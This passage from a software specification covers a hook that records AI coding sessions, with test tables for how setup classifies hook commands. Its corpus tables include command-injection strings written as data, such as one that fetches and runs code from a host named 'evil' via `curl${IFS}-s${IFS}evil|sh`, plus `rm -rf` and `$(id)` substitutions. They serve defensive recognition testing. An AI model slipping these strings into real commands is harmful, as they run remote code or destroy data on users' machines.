| 8–9 | R10, unparseable payload | `NOT JSON`, then an empty payload, `Stop` | standard output is `{}` each time |
| 10 | R10, exactly once | `AGY_STOP`, `Stop` | exactly one line on standard output |
| 11 | R7, content | `AGY_STOP`, `Stop` | the content is `[AGENT] Session turn completed (NO_TOOL_CALL)` |
| 12–13 | R11, Claude Code `Stop` | `CLAUDE_STOP`, no argument | standard output empty, and `persisted agent-response` |
| 14 | R11, Claude Code `UserPromptSubmit` | `CLAUDE_PROMPT`, no argument | standard output empty, and `persisted user-prompt` |
| 15 | R11, Gemini CLI `BeforeAgent` shape | `{"user_input":"gemini prompt"}` | standard output empty, and `persisted user-prompt` |
| 16 | R11, Gemini CLI `AfterModel` shape | `{"model_response":"gemini answer"}` | standard output empty, and `persisted agent-response` |
| 17 | R11, Copilot CLI | `{"session_id":"abc12345","workspace_dir":".../wsproj","prompt":"p"}` | standard output empty, and room `transcripts/wsproj-*-abc12345` |
| 18 | R11, issue #91 | `{"hook_event_name":"PostToolUse","tool_name":"Bash"}` | standard output empty, and nothing persisted |

Since version 2.1.0 of this spec, cases 12 and 13 need a payload whose transcript yields a
summary: without one, a `Stop` event records nothing (requirement 10).

Cases 7 to 10 never reached the mock `curl` and are textually unchanged. The
assertion "exactly one EXIT trap is installed in the hook" is absent from both
runs, which is why each counts 105 assertions where the suite counted 106 at
`a7468111`.

**Scenario:** A transcript command carrying shell syntax blocks the add on every CLI

Given, on one event of each of the four CLIs' user-level configurations, the
command `MEMPALACE_TRANSCRIPT_ENABLED="1" bash /x/hooks/mempalace-transcript.sh`,
and on another event the command
`bash /opt/prep.sh && bash /repo/hooks/mempalace-transcript.sh`. On
Antigravity CLI, each sits in its event's array inside the
`crewrig-mempalace-transcript` named hook, beside an own `legacy-enabled`
command.
When setup runs and the user enables session recording, then, on a copy of
the same configuration, when the user declines, and then when the user cancels
Then on every path both commands stay byte-identical, and neither event
receives a direct-form command. The report names each command by the event
and the script path it names. For the first, it gives the name
`MEMPALACE_TRANSCRIPT_ENABLED` and not its value. For the second, which
carries no assignment, it says that the command keeps a command line the
framework does not write. On Antigravity CLI, the enable path removes the own
`legacy-enabled` command from each array and keeps every other element, per
requirement 23(c). The decline and cancel paths rewrite that own command in
place, per requirement 23. On every CLI, every event ends with at most one
transcript command that setup wrote or rewrote, and an event holding one of
the two commands above gets none.

**Scenario:** An operator command that names the hook script beside shell syntax blocks the add

Given, on an event the manifest registers, the operator's command
`cat /x/hooks/mempalace-transcript.sh | wc`, which never runs the hook
When setup runs and the user enables session recording
Then both twins class that command `foreign-prefix`. It stays byte-identical
and is reported, and the event receives no direct-form command, so session
recording does not fire on that event until the operator removes or changes
the command. This is the accepted cost of the owner's ruling of 2026-10-07.
The commands `cat /x/hooks/mempalace-transcript.sh.bak | wc -l` and
`echo mempalace-transcript.sh; ls` stay `no`, because neither names
`/mempalace-transcript.sh` or `/mempalace-transcript.ts` as a whole path word.

**Scenario:** The corpus pins the shell-safety class in both twins

Given `scripts/tests/fixtures/mempalace-transcript/recognition-corpus.json`
at the implementation PR's head, holding 99 rows
When the Bash predicate and the TypeScript recogniser classify every row
Then both return the row's `transcript` value. These 21 rows exist at
`fb2668be`, classed `no` there, and keep their command:

| Command | Class |
|---|---|
| `MEMPALACE_TRANSCRIPT_ENABLED="1" bash /x/mempalace-transcript.sh` | `foreign-prefix` |
| `bash /opt/prep.sh && bash /repo/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `bash /repo/hooks/mempalace-transcript.sh; rm -rf /tmp/x` | `foreign-prefix` |
| `bash $(echo /repo)/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_TRANSCRIPT_ENABLED=1 backup.sh;/bin/bash /repo/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_TRANSCRIPT_ENABLED=1 MEMPALACE_PYTHON=x;notify-send;true bash /repo/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_TRANSCRIPT_ENABLED=1 MEMPALACE_PYTHON=$(curl${IFS}-s${IFS}evil\|sh) bash /repo/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `` MEMPALACE_TRANSCRIPT_ENABLED=1 MEMPALACE_PYTHON=`id` bash /repo/hooks/mempalace-transcript.sh `` | `foreign-prefix` |
| `MEMPALACE_TRANSCRIPT_ENABLED=1 node /a\|/repo/hooks/mempalace-transcript.ts` | `foreign-prefix` |
| `prep&&/usr/bin/env bash /repo/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `prep;/bin/bash /repo/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `bash /opt/prep.sh;/repo/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `bash /opt/prep.sh&&/repo/mempalace-transcript.sh` | `foreign-prefix` |
| `bash "$(prep)/repo/hooks/mempalace-transcript.sh"` | `foreign-prefix` |
| `` bash "`prep`/repo/hooks/mempalace-transcript.sh" `` | `foreign-prefix` |
| `bash /repo/hooks/mempalace-transcript.sh` + line feed + `prep` | `foreign-prefix` |
| `bash /repo/hooks/mempalace-transcript.sh Stop` + carriage return | `foreign-prefix` |
| `bash "$(pwd)/hooks/mempalace-transcript.sh"` | `foreign-prefix` |
| `` node "`pwd`/hooks/mempalace-transcript.ts" claude-code `` | `foreign-prefix` |
| `X=$(id) node "/x/hooks/mempalace-transcript.ts" claude-code` | `foreign-prefix` |
| `bash '/x/$(id)/hooks/mempalace-transcript.sh'` | `foreign-prefix` |

These 25 rows are added:

| Command | Class |
|---|---|
| `MEMPALACE_TRANSCRIPT_ENABLED='1' bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=$HOME/py MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=/opt/py\3 MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=/opt/py* MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=/opt/py? MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=/opt/py[3] MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=/opt/{py,py3} MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=a#b MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=~/py MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=a&b MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=a\|b MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=a<b MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=a>b MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_PYTHON=(a) MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `/opt/b*n/bash /x/hooks/mempalace-transcript.sh` | `foreign-prefix` |
| `MEMPALACE_TRANSCRIPT_ENABLED="1" node "/x/hooks/mempalace-transcript.ts" claude-code` | `foreign-prefix` |
| `MEMPALACE_TRANSCRIPT_ENABLED="1" bash "/x/hooks/mempalace-transcript.sh" Stop` | `foreign-prefix` |
| `bash /x/hooks/mempalace-transcript.sh \| tee /tmp/log` | `foreign-prefix` |
| `bash /x/hooks/mempalace-transcript.sh > /tmp/log` | `foreign-prefix` |
| `bash /x/hooks/mempalace-transcript.sh < /dev/null` | `foreign-prefix` |
| `bash /x/hooks/mempalace-transcript.sh &` | `foreign-prefix` |
| `(bash /x/hooks/mempalace-transcript.sh)` | `foreign-prefix` |
| `node "/x/hooks/mempalace-transcript.ts" claude-code; true` | `foreign-prefix` |
| `cat /x/hooks/mempalace-transcript.sh.bak \| wc -l` | `no` |
| `echo mempalace-transcript.sh; ls` | `no` |

These rows keep their class:

| Command | Class |
|---|---|
| `bash "$CLAUDE_PROJECT_DIR/hooks/mempalace-transcript.sh"` | `legacy-unmarked` |
| `set NoDefaultCurrentDirectoryInExePath=1&& node C:/Users/ana/crewrig/hooks/mempalace-transcript.ts claude-code` | `direct` |
| `bash "/x/hooks/mempalace-transcript.sh" Stop extra` | `no` |

In these tables, `\|` stands for a single `|`, and "+ line feed" or "+
carriage return" stands for that one character inside the command string.

## Out of scope

- `hooks/worktree-git-guard.sh`, `scripts/worktree-claim.sh` and the guard
  entries of the four manifests: row C2 (#1328).
- Migrating `scripts/setup-*-interactive.sh`, `scripts/lib/tls-delegation.sh`,
  `scripts/lib/tls-exec.sh`, `scripts/lib/usage-capture-optin.sh` or
  `scripts/lib/common.sh`, and changing the format of `tls-env.sh`: row F1
  (#1335) and row J4. These files change here only where the rewiring needs it.
- Migrating `scripts/tests/test-mempalace-transcript-hook.sh` or any other
  Bash suite to TypeScript: row J1a (#1340) and J1b (#1341).
- Deleting the installed copies of the shell hook under the CLIs' own
  directories; requirement 25 reports them.
- Dropping the `PostToolUse` registration from the Claude Code manifest, or
  changing which events each CLI registers; the hook's guard keeps that event
  cheap.
- Changing what is recorded: entry types, content templates, the wing, the
  room scheme, the `added_by` value, the classification of events that carry no
  `hook_event_name` (such as Copilot CLI's), and the MemPalace tool contract.
- Writing or rotating the daemon token, and changing the daemon, its endpoint
  defaults or `scripts/lib/usage-store/mcp.js`'s own request behaviour.
- The `MEMPALACE_TRANSCRIPT_ENABLED` and `MEMPALACE_PYTHON` entries setup
  writes into Claude Code's `env` block; they stay as they are.
- Using a trust value for the hook's own request, which is plain HTTP to the
  daemon.
- Windows service management (row D), the symbolic-link fallback (row E), and
  re-measuring rows 37–37f.
- Making the hook work when `node` is missing or older than 24 when it fires,
  beyond the shim's message (requirement 2) and the documentation of
  requirement 34.

- Case 17 of §5 of `scripts/tests/test-setup-antigravity-transcript.sh` under an exported `CLAUDE_PROJECT_DIR`. When the
  environment running the suite exports `CLAUDE_PROJECT_DIR`, case 17 fails with
  both hooks, because requirement 9, like the shell hook, puts that variable
  before the payload's `workspace_dir`. The sensitivity predates this ticket, CI
  does not export the variable, and the re-host does not touch it. Making the
  case hermetic against it is left out: it would change the suite beyond the
  move of observation that requirement 32 allows, and the hook's behaviour stays
  as it is.
- Some commands that the shell can run as the hook stay `no`,
  and this spec does not change them. On the enable path, such an event
  receives the direct form beside the command and records twice. One kind is a
  command outside the recognition signature that carries none of the syntax of
  the out-of-signature rule of requirement 24. An example is a quoted prefix
  value holding a space,
  `MEMPALACE_PYTHON="/a b/py" MEMPALACE_TRANSCRIPT_ENABLED=1 bash /x/hooks/mempalace-transcript.sh`.
  The other kind is the argument forms requirement 24 excludes, such as `Stop extra`, which the hook still accepts as shape (b).
  Both twins class these `no` at `72dd0c76`. Neither is caused by S1, and
  neither is part of finding `i1-F5`. Changing them needs its own ticket,
  because it widens the grammar that C1's and C2's shared signature serves.

## Open questions

None. The user decided the following on 2026-10-05, at the MINIMAL-mode
interview relayed by the orchestrator. They are recorded here so each one reads
as a decision, with the alternatives it rejected.

- **Q1 — Enablement of the direct form (requirement 4).** No direct form can
  carry `MEMPALACE_TRANSCRIPT_ENABLED=1` on Windows (row 37c). Decided by the
  user on 2026-10-05: the CLI-identifier argument stands for consent; the
  variable set to a non-empty value other than `1` still disables recording;
  the legacy shapes stay gated on `1`. Rejected: ignoring the variable in the
  direct form; a state file under `~/.crewrig/`; keeping the variable as the
  sole gate with a parity gap for Gemini CLI, Copilot CLI and Antigravity CLI
  on Windows.
- **Q2 — Oracle for the hook's own suite (requirement 32).** The suite observes
  the hook through a `curl` stub that the TypeScript hook can never call.
  Decided by the user on 2026-10-05: a preparatory pull request of this ticket
  moves the observation to a loopback stub daemon and proves it against the
  shell hook; the implementation PR leaves the suite unchanged; the three
  source-text assertions go under the second exception of parent requirement
  13 and are replaced by TypeScript tests; no delta of spec 0215. Rejected: a
  delta of spec 0215 adding a third exception to requirement 13; migrating the
  suite here.
- **Q3 — Single definition of endpoint and token path (requirements 13 and
  14).** Decided by the user on 2026-10-05: reuse `endpoint()` and
  `tokenPath()` of `scripts/lib/usage-store/mcp.js`, which already port
  `common.sh` and are checked against it, with a variant that creates no
  directory; the hook keeps its own request, its 5-second bound and its status
  codes 3 and 4. Rejected: reusing `call()` too (a 2-second bound and other
  failure classes); a new `scripts/lib/mempalace-daemon.ts` porting `common.sh`
  a second time.
- **Q4 — The trust file reader (requirement 16).** The hook's only request is
  plain HTTP, so the file changes only the environment of the Git process it
  spawns. Decided by the user on 2026-10-05: build the reader here,
  all-or-nothing on a malformed file with one line on standard error, as the
  contract row F1 inherits. Rejected: dropping the trust file from the hook and
  leaving the reader to F1; applying the lines that parse and skipping the
  rest.
- **Superseded install requirements (requirement 21).** Requirement 21 ends the
  install of a copy under each CLI's directory and the enabling prefix, which
  spec 0116 requirements 13 and 14 (Antigravity CLI) and spec 0169
  requirement 1 (all four setups) require. Decided by the user on 2026-10-05:
  this spec records the supersession, for this hook, as spec 0243 records its
  deviations from spec 0211, and no delta of spec 0116 or spec 0169 is opened.
  The reason is parent requirement 3, which runs every migrated script from
  inside a cloned repository.
- **Descriptor fields (requirement 28).**
  `scripts/lib/hook-descriptor.ts` cannot say four things:
  - an argument-less legacy command;
  - an environment prefix the framework owns and drops;
  - a rewrite that targets the running checkout, whatever path the command
    names;
  - a script path outside a `/hooks/` directory (`anyScriptDir`, requirement
    28).

  No C1 or C2 descriptor carries any of the four. Back-fill responsibility:
  this ticket's implementation PR adds them as optional fields under
  requirement 28, leaving `USAGE_CAPTURE`, `ANTIGRAVITY_STATUSLINE` and
  `WORKTREE_GIT_GUARD` unchanged, so no delta of spec 0243 or spec 0248 is
  needed.
